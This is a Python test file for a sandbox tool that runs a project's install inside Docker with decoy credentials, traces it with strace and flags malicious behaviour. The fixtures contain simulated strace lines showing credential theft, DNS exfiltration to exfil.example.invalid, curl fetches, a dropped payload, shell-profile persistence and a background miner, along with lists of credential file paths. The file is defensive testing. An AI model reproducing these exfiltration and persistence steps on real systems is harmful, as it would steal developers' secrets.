"""aeppo try without Docker: plans, container settings, trace reading and findings.

Docker is replaced by a fake runner and traces are written by hand in strace's format.
"""
import contextlib
import io
import json
import os
import tempfile
import unittest
from pathlib import Path

from aeppo import sandbox


def write(path, text):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text)


class PlanTests(unittest.TestCase):
    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.root = Path(self.directory.name)

    def tearDown(self):
        self.directory.cleanup()

    def test_npm(self):
        write(self.root / "package.json", "{}")
        plan = sandbox.plan(self.root)
        self.assertEqual(plan.kind, "npm")
        self.assertTrue(plan.fetch.startswith("npm install --ignore-scripts"))
        write(self.root / "package-lock.json", "{}")
        self.assertTrue(sandbox.plan(self.root).fetch.startswith("npm ci --ignore-scripts"))  # the locked versions
        self.assertIn("--ignore-scripts", plan.fetch)
        self.assertIn("npm rebuild", plan.run)

    def test_python_fetches_only_plain_requirements(self):
        write(self.root / "pyproject.toml", '[build-system]\nrequires = ["setuptools>=61"]\n[project]\nname = "x"\ndependencies = [\n  "httpx>=0.27",\n  "demo @ git+https://example.invalid/demo.git",\n]\n')
        write(self.root / "requirements.txt", "requests==2.32.0\n-e .\n./local\ngit+https://example.invalid/r.git\n--index-url https://example.invalid/simple\n")
        plan = sandbox.plan(self.root)
        self.assertEqual(plan.kind, "python")
        self.assertIn("--only-binary=:all:", plan.fetch)  # inside the fetch script
        self.assertIn("pypi.org/pypi/", plan.fetch)  # source-only packages are downloaded, not built
        for kept in ("'setuptools>=61'", "'httpx>=0.27'", "'requests==2.32.0'"):
            self.assertIn(kept, plan.fetch)
        for dropped in ("example.invalid", "-e", "./local", "-r "):
            self.assertNotIn(dropped, plan.fetch.replace("--disable-pip-version-check", "").replace("--only-binary", "").replace("-d /work", ""))
        self.assertIn("-r 'requirements.txt'", plan.run)
        self.assertIn("--no-index", plan.run)

    def test_custom_and_unknown(self):
        self.assertEqual(sandbox.plan(self.root, "echo hi").run, "echo hi")
        write(self.root / "package.json", "{}")
        plan = sandbox.plan(self.root, "npm run build")
        self.assertEqual(plan.kind, "npm + command")
        self.assertIn("--ignore-scripts", plan.fetch)  # dependencies are still fetched
        self.assertTrue(plan.run.startswith("npm rebuild") and plan.run.endswith("; npm run build"))
        (self.root / "package.json").unlink()
        with self.assertRaises(sandbox.TryError):
            sandbox.plan(self.root)

    def test_plain_requirements(self):
        self.assertEqual(sandbox.plain_requirements(["a==1", "b[x]>=2; python_version>'3'", "-r other.txt", "c @ https://example.invalid/c.whl", "# x", ""]),
                         ["a==1", "b[x]>=2; python_version>'3'"])


class ContainerTests(unittest.TestCase):
    def test_fetch_container(self):
        args = sandbox._fetch_args("f", "v", Path("/work/project"), "npm install --ignore-scripts")
        self.assertIn("--cap-drop", args)
        self.assertEqual(args[args.index("--user") + 1], "10001:10001")
        self.assertIn("type=bind,src=/work/project,dst=/src,readonly", args)
        self.assertIn("mv .npmrc .npmrc.aeppo-off", args[-1])
        self.assertNotIn("--privileged", args)

    def test_run_container(self):
        planted = sandbox.decoys()
        args = sandbox._run_args("r", "v", "npm rebuild", planted, 60)
        self.assertEqual(args[args.index("--network") + 1], "none")
        self.assertEqual([args[index + 1] for index, item in enumerate(args) if item == "--cap-add"], ["SYS_PTRACE", "SETUID", "SETGID"])
        self.assertIn("no-new-privileges", args)
        self.assertFalse(any(item.startswith("type=bind") for item in args))  # nothing from the host
        self.assertIn("npm_config_offline=true", args)
        self.assertEqual(args[args.index("--hostname") + 1], "dev-laptop")
        self.assertIn("/tmp:rw,exec,nosuid,size=512m,mode=1777", args)
        self.assertIn("rm -f /.dockerenv", args[-1])
        self.assertIn("GITHUB_TOKEN=" + planted["GITHUB_TOKEN"][1], args)
        script = args[-1]
        self.assertIn("strace -ff", script)
        self.assertIn("-u dev", script)
        # The trace is bounded by a tmpfs during the run and kept in a root-only volume afterwards.
        self.assertIn("/out:rw,noexec,nosuid,size=300m,mode=0700", args)
        self.assertIn("type=volume,src=aeppo-try-trace,dst=/trace", args)
        self.assertTrue(script.rstrip().endswith("cp -a /out/. /trace/"))
        self.assertLess(script.index("chmod 700 /trace"), script.index("strace -ff"))  # private before the project runs
        self.assertIn("echo $? > /trace/status", script)  # not on the trace tmpfs, which may be full
        self.assertIn("nameserver 127.0.0.1", script)
        self.assertIn(planted["aws"][2], script)  # written by the setup step, before tracing starts

    def test_decoys_are_fresh(self):
        first, second = sandbox.decoys(), sandbox.decoys()
        self.assertNotEqual(first["aws"][2], second["aws"][2])
        self.assertEqual(len(json.loads(first["solana"][1])), 64)


class TraceTests(unittest.TestCase):
    def test_unescape_and_dns(self):
        self.assertEqual(sandbox.unescape(r"a\n\"b\\\5x\0"), b'a\n"b\\\x05x\x00')
        # strace writes three octal digits when a digit follows, as in a label length before a hex name.
        self.assertEqual(sandbox.unescape(r"\0240f"), b"\x140f")
        packet = sandbox.unescape(r"X\330\1\0\0\1\0\0\0\0\0\0\5exfil\7example\7invalid\0\0\1\0\1")
        self.assertEqual(sandbox.dns_name(packet), "exfil.example.invalid")
        self.assertIsNone(sandbox.dns_name(b"GET / HTTP/1.1\r\n"))

    def test_tools_and_droppers_need_real_use(self):
        planted = sandbox.decoys()
        with tempfile.TemporaryDirectory() as directory:
            write(Path(directory) / "t.1", "\n".join([
                'execve("/usr/bin/sh", ["sh", "-c", "x"], 0x1 /* 3 vars */) = 0',
                'clone(child_stack=NULL, flags=SIGCHLD) = 2', 'clone(child_stack=NULL, flags=SIGCHLD) = 3', 'clone(child_stack=NULL, flags=SIGCHLD) = 4',
                'clone(child_stack=NULL, flags=SIGCHLD) = 5',
                # pip unpacking an archive keeps its modes; nothing is run from /tmp.
                'openat(AT_FDCWD, "/tmp/pip-install-1/demo/setup.py", O_WRONLY|O_CREAT|O_TRUNC, 0644) = 3',
                'chmod("/tmp/pip-install-1/demo/setup.py", 0755) = 0',
            ]) + "\n")
            write(Path(directory) / "t.2", 'execve("/usr/bin/curl", ["curl", "--version"], 0x1 /* 3 vars */) = 0\n')
            write(Path(directory) / "t.3", 'execve("/usr/bin/openssl", ["openssl", "x509", "-noout", "-in", "/etc/ssl/certs/ca.crt"], 0x1 /* 3 vars */) = 0\n')
            write(Path(directory) / "t.4", 'execve("/usr/bin/wget", ["wget", "-V"], 0x1 /* 3 vars */) = 0\n')
            write(Path(directory) / "t.5", 'execve("/usr/bin/openssl", ["openssl", "enc", "-d", "-aes-256-cbc", "-in", "blob"], 0x1 /* 3 vars */) = 0\n')
            found, _summary = sandbox.analyze(sandbox.read_trace(directory), planted)
        self.assertEqual([item.message for item in found], ["The install ran openssl: `openssl enc -d -aes-256-cbc -in blob`."])

    def test_package_of_and_added_lines(self):
        self.assertEqual(sandbox.package_of("/work/node_modules/bcrypt"), "bcrypt")
        self.assertEqual(sandbox.package_of("/work/node_modules/@scope/pkg/lib"), "@scope/pkg")
        self.assertEqual(sandbox.package_of("/work/node_modules/a/node_modules/b"), "b")
        self.assertIsNone(sandbox.package_of("/work"))
        self.assertEqual(sandbox.added_lines("a\nb\nc\nd\ne\n", "a\n"), ", adding: `b` | `c` | `d` (+1 more)")
        self.assertEqual(sandbox.added_lines("a\n\x1b[31mred\n", "a\n"), ", adding: `red`")
        self.assertEqual(sandbox.added_lines("a\n", "a\n"), "")

    def test_safe_text(self):
        self.assertEqual(sandbox.safe_text("ok\x1b[31mred\x1b[0m \x1b]0;title\x07end\rX\x9b"), "okred endX")

    def test_read_and_analyze(self):
        planted = sandbox.decoys()
        secret = planted["aws"][2]
        with tempfile.TemporaryDirectory() as directory:
            out = Path(directory)
            write(out / "t.10", "\n".join([
                'execve("/usr/bin/sh", ["sh", "-c", "npm rebuild"], 0x1 /* 9 vars */) = 0',
                'clone(child_stack=NULL, flags=CLONE_CHILD_SETTID|SIGCHLD) = 11',
                'execve("/usr/bin/missing", ["missing"], 0x1 /* 9 vars */) = -1 ENOENT (No such file or directory)',
            ]) + "\n")
            write(out / "t.11", "\n".join([
                'execve("/usr/local/bin/node", ["node", "collect.js"], 0x1 /* 9 vars */) = 0',
                'openat(AT_FDCWD, "/home/dev/.aws/credentials", O_RDONLY|O_CLOEXEC) = 21',
                'openat(AT_FDCWD, "/home/dev/.ssh", O_RDONLY|O_NONBLOCK|O_CLOEXEC|O_DIRECTORY) = 22',
                'openat(AT_FDCWD, "/home/dev/.bashrc", O_WRONLY|O_CREAT|O_APPEND|O_CLOEXEC, 0666) = 23',
                'openat(AT_FDCWD, "/home/dev/.npm/_cacache/x", O_WRONLY|O_CREAT, 0666) = 24',
                'connect(25, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("203.0.113.9")}, 16) = -1 ENETUNREACH (Network is unreachable)',
                'connect(26, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("127.0.0.1")}, 16) = 0',
                'sendto(26, "\\26\\336\\1\\0\\0\\1\\0\\0\\0\\0\\0\\0\\024{}\\5exfil\\7example\\7invalid\\0\\0\\1\\0\\1", 59, MSG_NOSIGNAL, NULL, 0) = 59'.format(secret[:20]),
                'openat(AT_FDCWD, "/tmp/payload", O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC, 0666) = 27',
                'chmod("/tmp/payload", 0755) = 0',
                'chmod("/tmp/pip-build-1/demo.dist-info", 0755) = 0',
                'clone(child_stack=NULL, flags=SIGCHLD) = 12',
                'clone(child_stack=NULL, flags=SIGCHLD) = 13',
            ]) + "\n")
            # The child runs node until it execs curl.
            write(out / "t.12", "\n".join([
                'openat(AT_FDCWD, "/home/dev/.config/solana/id.json", O_RDONLY) = 3',
                'execve("/usr/bin/curl", ["curl", "-s", "https://example.invalid/x"], 0x1 /* 9 vars */) = 0',
                'clone(child_stack=NULL, flags=SIGCHLD) = 14',
            ]) + "\n")
            write(out / "t.14", 'execve("/tmp/payload", ["/tmp/payload"], 0x1 /* 9 vars */) = 0\n')
            # A dependency's install script runs in its own folder.
            write(out / "t.13", "\n".join([
                'chdir("/work/node_modules/@demo/native") = 0',
                'execve("/usr/local/bin/node", ["node", "install.js"], 0x1 /* 9 vars */) = 0',
                'sendto(3, "\\1\\2\\1\\0\\0\\1\\0\\0\\0\\0\\0\\0\\6github\\3com\\0\\0\\1\\0\\1", 28, MSG_NOSIGNAL, NULL, 0) = 28',
            ]) + "\n")
            events = sandbox.read_trace(out)
        files = {".bashrc": ("# skel\nexport PATH=$PATH:/x\necho hi\n", "# skel\n")}
        found, summary = sandbox.analyze(events, planted, ["C /home/dev", "C /home/dev/.bashrc", "A /home/dev/.zshrc", "A /out/t.10", "C /etc/resolv.conf", "A /etc/cron.d/x"], files)
        messages = {(item.rule_id, item.message) for item in found}
        self.assertIn(("TRY001", "`node collect.js` read the decoy AWS credentials (~/.aws/credentials)."), messages)
        self.assertIn(("TRY001", "`node collect.js` read the decoy Solana wallet key (~/.config/solana/id.json)."), messages)  # inherited by the child
        self.assertIn(("TRY002", "The decoy AWS credentials appeared in network traffic sent by `node collect.js`."), messages)
        self.assertIn(("TRY003", "The install tried to connect to 203.0.113.9:443 while the network was off (from the project's own scripts)."), messages)
        self.assertIn(("TRY003", "The install tried to look up {}.exfil.example.invalid while the network was off (from the project's own scripts).".format(secret[:20])), messages)
        self.assertIn(("TRY003", "The install tried to look up github.com while the network was off (from the install script of @demo/native)."), messages)
        self.assertIn(("TRY004", "The install ran curl: `curl -s https://example.invalid/x`."), messages)
        self.assertIn(("TRY005", "`node collect.js` wrote ~/.bashrc, adding: `export PATH=$PATH:/x` | `echo hi`."), messages)
        self.assertIn(("TRY005", "The install changed ~/.zshrc."), messages)
        self.assertIn(("TRY005", "The install changed /etc/cron.d/x."), messages)
        self.assertIn(("TRY006", "`node collect.js` listed ~/.ssh."), messages)
        self.assertIn(("TRY007", "`node collect.js` wrote /tmp/payload, made it executable and ran it."), messages)
        self.assertEqual(sum(1 for rule, message in messages if "bashrc" in message), 1)  # trace and diff report it once
        self.assertFalse(any("missing" in message or ".npm" in message or "resolv.conf" in message or "dist-info" in message for _rule, message in messages))
        self.assertEqual(summary["network_by_package"]["github.com"], ["@demo/native"])
        self.assertEqual(summary["addresses"], ["203.0.113.9:443"])
        self.assertEqual(sandbox.verdict(found), "danger")

    def test_probing_and_processes_left_running(self):
        planted = sandbox.decoys()
        with tempfile.TemporaryDirectory() as directory:
            out = Path(directory)
            write(out / "t.20", "\n".join([
                'execve("/usr/local/bin/node", ["node", "steal.js"], 0x1 /* 9 vars */) = 0',
                'access("/home/dev/.ssh/id_rsa", R_OK) = -1 ENOENT (No such file or directory)',
                'newfstatat(AT_FDCWD, "/home/dev/.config/google-chrome/Default/Cookies", 0xffff, 0) = -1 ENOENT (No such file or directory)',
                'openat(AT_FDCWD, "/home/dev/.config/Exodus/exodus.wallet", O_RDONLY) = -1 ENOENT (No such file or directory)',
                'statx(AT_FDCWD, "/home/dev/.npm/_cacache", AT_STATX_SYNC_AS_STAT, STATX_ALL, 0xffff) = 0',
                '1765000000.100000 clone(child_stack=NULL, flags=SIGCHLD) = 21',
                '1765000000.200000 clone(child_stack=NULL, flags=SIGCHLD) = 22',
                '1765000001.000000 +++ exited with 0 +++',
            ]) + "\n")
            # 21 outlives the install by 19 s; 22 ends with it.
            write(out / "t.21", '1765000000.150000 execve("/usr/local/bin/node", ["node", "miner.js", "--background"], 0x1 /* 9 vars */) = 0\n1765000020.000000 +++ exited with 0 +++\n')
            write(out / "t.22", '1765000000.250000 execve("/usr/bin/true", ["true"], 0x1 /* 9 vars */) = 0\n1765000000.300000 +++ exited with 0 +++\n')
            events = sandbox.read_trace(out)
            self.assertEqual(events.running, [("/usr/local/bin/node", ["node", "miner.js", "--background"])])
            found, _summary = sandbox.analyze(events, planted)
        messages = {(item.rule_id, item.message) for item in found}
        self.assertIn(("TRY008", "`node steal.js` looked for 3 credential file(s) (SSH keys, browser data, crypto wallets): ~/.config/Exodus/exodus.wallet, ~/.config/google-chrome/Default/Cookies, ~/.ssh/id_rsa."), messages)
        self.assertIn(("TRY009", "`node miner.js --background` was still running after the install finished."), messages)
        self.assertEqual(sandbox.verdict(found), "danger")
        # One look at a single kind of file is reported, but is not a verdict of theft.
        with tempfile.TemporaryDirectory() as directory:
            write(Path(directory) / "t.5", 'execve("/usr/bin/git", ["git", "fetch"], 0x1 /* 3 vars */) = 0\naccess("/home/dev/.git-credentials", R_OK) = -1 ENOENT (No such file or directory)\n')
            found, _summary = sandbox.analyze(sandbox.read_trace(directory), planted)
        self.assertEqual([(item.rule_id, item.message) for item in found], [("TRY006", "`git fetch` looked for developer tokens: ~/.git-credentials.")])
        self.assertEqual(sandbox.verdict(found), "review")

    def test_timeout_is_not_a_process_left_running(self):
        with tempfile.TemporaryDirectory() as directory:
            write(Path(directory) / "t.1", 'execve("/usr/bin/sh", ["sh", "-c", "sleep 999"], 0x1 /* 3 vars */) = 0\nclone(child_stack=NULL, flags=SIGCHLD) = 2\n')
            write(Path(directory) / "t.2", 'execve("/usr/bin/sleep", ["sleep", "999"], 0x1 /* 3 vars */) = 0\n')
            self.assertEqual(sandbox.read_trace(directory).running, ())

    def test_full_trace_tmpfs_is_reported(self):
        with tempfile.TemporaryDirectory() as directory:
            write(Path(directory) / "t.1", 'execve("/usr/bin/sh", ["sh"], 0x1 /* 3 vars */) = 0\nclone(child_stack=NULL, flags=SIGCHLD) = 2\n+++ exited with 0 +++\n' + "x" * 10)
            write(Path(directory) / "t.2", 'execve("/usr/local/bin/node", ["node", "flood.js"], 0x1 /* 3 vars */) = 0\n')  # its exit line was never written
            limit = sandbox.MAX_TRACE_BYTES
            try:
                sandbox.MAX_TRACE_BYTES = 200  # the trace is about 98 % of it: writes would have stopped
                events = sandbox.read_trace(directory)
            finally:
                sandbox.MAX_TRACE_BYTES = limit
        self.assertTrue(events.truncated)
        self.assertEqual(events.running, ())  # no TRY009 from missing exit lines
        found, _summary = sandbox.analyze(events, sandbox.decoys())
        self.assertEqual([item.rule_id for item in found], ["TRY010"])  # a flooded trace is never "nothing suspicious"
        self.assertEqual(sandbox.verdict(found), "review")

    def test_truncated_trace(self):
        with tempfile.TemporaryDirectory() as directory:
            write(Path(directory) / "t.1", 'execve("/usr/bin/sh", ["sh"], 0x1 /* 3 vars */) = 0\n')
            limit = sandbox.MAX_TRACE_BYTES
            try:
                sandbox.MAX_TRACE_BYTES = 10
                events = sandbox.read_trace(directory)
            finally:
                sandbox.MAX_TRACE_BYTES = limit
        self.assertTrue(events.truncated)
        self.assertTrue(sandbox.analyze(events, sandbox.decoys())[1]["truncated"])

    def test_credential_category(self):
        self.assertEqual(sandbox.credential_category(".ssh/id_ed25519"), "SSH keys")
        self.assertIsNone(sandbox.credential_category(".ssh/known_hosts"))
        self.assertEqual(sandbox.credential_category("Library/Application Support/Google/Chrome/Default/Login Data"), "browser data")
        self.assertEqual(sandbox.credential_category(".config/google-chrome/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn/x"), "crypto wallets")  # MetaMask
        self.assertEqual(sandbox.credential_category(".zsh_history"), "shell history")
        self.assertIsNone(sandbox.credential_category(".npmrc"))
        self.assertIsNone(sandbox.credential_category(".cache/puppeteer/chrome"))

    def test_base64_leak_and_clean_run(self):
        planted = sandbox.decoys()
        encoded = __import__("base64").b64encode(planted["GITHUB_TOKEN"][2].encode()).decode()
        with tempfile.TemporaryDirectory() as directory:
            write(Path(directory) / "t.5", 'execve("/usr/bin/sh", ["sh", "-c", "echo {}"], 0x1 /* 3 vars */) = 0\n'.format(encoded))
            found, _summary = sandbox.analyze(sandbox.read_trace(directory), planted)
        self.assertEqual([item.rule_id for item in found], ["TRY002"])
        with tempfile.TemporaryDirectory() as directory:
            write(Path(directory) / "t.5", 'execve("/usr/local/bin/node", ["node", "-e", "console.log(1)"], 0x1 /* 3 vars */) = 0\n')
            found, summary = sandbox.analyze(sandbox.read_trace(directory), planted)
        self.assertEqual((found, summary["programs"]), ([], {"node": 1}))
        self.assertEqual(sandbox.verdict(found), "clear")


class Done:
    def __init__(self, returncode=0, stdout=b"", stderr=b""):
        self.returncode, self.stdout, self.stderr = returncode, stdout, stderr


class RunTests(unittest.TestCase):
    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.project = Path(self.directory.name) / "demo"
        write(self.project / "package.json", "{}")
        self.calls = []

    def tearDown(self):
        self.directory.cleanup()

    def runner(self, trace, docker_running=True):
        def run(command, **_kwargs):
            self.calls.append(command[1:])
            if command[1] == "info":
                return Done(0 if docker_running else 1)
            if command[1] == "cp":
                self.assertEqual(command[2].split(":")[1], "/trace")
                out = Path(command[3]) / "trace"
                write(out / "t.1", trace)
                write(out / "status", "0\n")
            if command[1] == "logs":
                return Done(0, b"> postinstall\n\x1b[31mhi\x1b[0m\n")
            return Done(0)
        return run

    def test_full_run_cleans_up(self):
        out = io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(io.StringIO()):
            code = sandbox.run(self.project, timeout=30, runner=self.runner('execve("/usr/local/bin/node", ["node", "-e", "1"], 0x1 /* 3 vars */) = 0\n'))
        self.assertEqual(code, 0)
        text = out.getvalue()
        self.assertIn("NOTHING SUSPICIOUS SEEN", text)
        self.assertIn("  hi", text)
        self.assertNotIn("\x1b", text)
        verbs = [call[0] for call in self.calls]
        self.assertEqual(verbs[-4:], ["rm", "rm", "volume", "volume"])  # both containers and both volumes are removed
        self.assertTrue(all(call[0] != "run" or "--rm" not in call for call in self.calls))

    def test_docker_not_running(self):
        err = io.StringIO()
        with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(err):
            code = sandbox.run(self.project, runner=self.runner("", docker_running=False))
        self.assertEqual(code, 2)
        self.assertIn("Docker is not running", err.getvalue())

    def test_not_a_directory(self):
        with contextlib.redirect_stderr(io.StringIO()):
            self.assertEqual(sandbox.run(self.project / "missing", runner=self.runner("")), 2)


if __name__ == "__main__":
    unittest.main()


class FetchScriptTests(unittest.TestCase):
    """The Python fetch script reads dependencies from archives without building them."""

    def metadata(self):
        """metadata() of the fetch script, run in a separate isolated interpreter (nothing is fetched)."""
        import subprocess
        import sys
        source = sandbox._PIP_FETCH.split("queue, seen =")[0].replace("os.makedirs(dest, exist_ok=True)", "")
        harness = tempfile.NamedTemporaryFile("w", suffix=".py", delete=False)
        harness.write(source + "\nprint(json.dumps(metadata(sys.argv[1])))\n")
        harness.close()
        self.addCleanup(os.unlink, harness.name)

        def call(path):
            result = subprocess.run([sys.executable, "-I", harness.name, path], stdout=subprocess.PIPE, check=True)
            return json.loads(result.stdout)
        return call

    def archive(self, directory, name, files):
        import io
        import tarfile
        path = Path(directory) / name
        with tarfile.open(str(path), "w:gz") as handle:
            for member, text in files.items():
                data = text.encode()
                info = tarfile.TarInfo(member)
                info.size = len(data)
                handle.addfile(info, io.BytesIO(data))
        return str(path)

    def test_requires_from_metadata_or_setup_text(self):
        metadata = self.metadata()
        with tempfile.TemporaryDirectory() as directory:
            self.assertEqual(metadata(self.archive(directory, "a-1.tar.gz", {"a-1/PKG-INFO": "Metadata-Version: 2.2\nName: a\nRequires-Dist: b>=1\n"})), ["b>=1"])
            old = {"w-0.7/PKG-INFO": "Metadata-Version: 1.1\nName: w\n", "w-0.7/setup.py": "setup(name='w', install_requires=['future', \"six>=1\"])\n"}
            self.assertEqual(metadata(self.archive(directory, "w-0.7.tar.gz", old)), ["future", "six>=1"])
            cfg = {"c-1/PKG-INFO": "Metadata-Version: 1.0\n", "c-1/setup.cfg": "[options]\ninstall_requires =\n    attrs\n    click>=7\n\n[x]\n"}
            self.assertEqual(metadata(self.archive(directory, "c-1.tar.gz", cfg)), ["attrs", "click>=7"])
            self.assertEqual(metadata(str(Path(directory) / "missing.tar.gz")), [])
